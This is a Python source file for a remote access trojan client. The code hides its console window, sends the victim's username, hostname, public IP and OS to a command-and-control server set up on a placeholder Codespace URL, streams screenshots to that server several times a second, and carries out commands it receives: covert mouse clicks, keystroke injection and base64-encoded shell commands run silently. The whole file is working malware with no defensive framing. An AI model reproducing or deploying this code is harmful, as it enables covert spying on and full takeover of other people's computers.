import os
import time
import json
import requests
import pyautogui
import platform
import socket
import io
import ctypes
import threading
import base64
import subprocess
from PIL import ImageGrab, Image

# --- Configuration ---
# Replace with your GitHub Codespace URL (e.g., https://your-codespace-name-8080.app.github.dev)
# IMPORTANT: Make sure the port 8080 in Codespaces is set to "Public"
C2_SERVER_URL = "https://YOUR_CODESPACE_URL"
CLIENT_ID = f"PC-{socket.gethostname()}-{os.getlogin()}"

# --- Stealth & Persistence ---
def hide_console():
    if platform.system() == "Windows":
        try:
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        except: pass

def get_system_info():
    try:
        ip = requests.get('https://api.ipify.org').text
    except: ip = "Unknown"
    return {
        "user": os.getlogin(),
        "hostname": socket.gethostname(),
        "ip": ip,
        "os": f"{platform.system()} {platform.release()}",
        "resolution": f"{pyautogui.size()[0]}x{pyautogui.size()[1]}"
    }

def report_to_c2():
    while True:
        try:
            data = {"id": CLIENT_ID, "info": get_system_info()}
            requests.post(f"{C2_SERVER_URL}/api/report", json=data, timeout=15)
            
            # Check for commands
            response = requests.get(f"{C2_SERVER_URL}/api/get_commands/{CLIENT_ID}", timeout=15)
            commands = response.json()
            for cmd in commands:
                handle_command(cmd)
        except: pass
        time.sleep(5)

def handle_command(cmd):
    try:
        if cmd['type'] == 'click':
            x, y = int(cmd['x']), int(cmd['y'])
            ghost = cmd['ghost'] == 'true'
            if ghost:
                old_x, old_y = pyautogui.position()
                pyautogui.click(x, y)
                pyautogui.moveTo(old_x, old_y)
            else:
                pyautogui.click(x, y)
        
        elif cmd['type'] == 'shell':
            shell_cmd = base64.b64decode(cmd['cmd']).decode()
            subprocess.Popen(shell_cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            
        elif cmd['type'] == 'type':
            text = base64.b64decode(cmd['text']).decode()
            pyautogui.write(text)
            
    except: pass

def stream_screen():
    while True:
        try:
            screenshot = ImageGrab.grab()
            img_byte_arr = io.BytesIO()
            screenshot.save(img_byte_arr, format='JPEG', quality=35)
            frame = img_byte_arr.getvalue()
            requests.post(f"{C2_SERVER_URL}/api/stream_upload/{CLIENT_ID}", data=frame, timeout=15)
        except: pass
        time.sleep(0.3) # Fast frame rate for live feel

if __name__ == "__main__":
    hide_console()
    threading.Thread(target=report_to_c2, daemon=True).start()
    threading.Thread(target=stream_screen, daemon=True).start()
    while True:
        time.sleep(10)
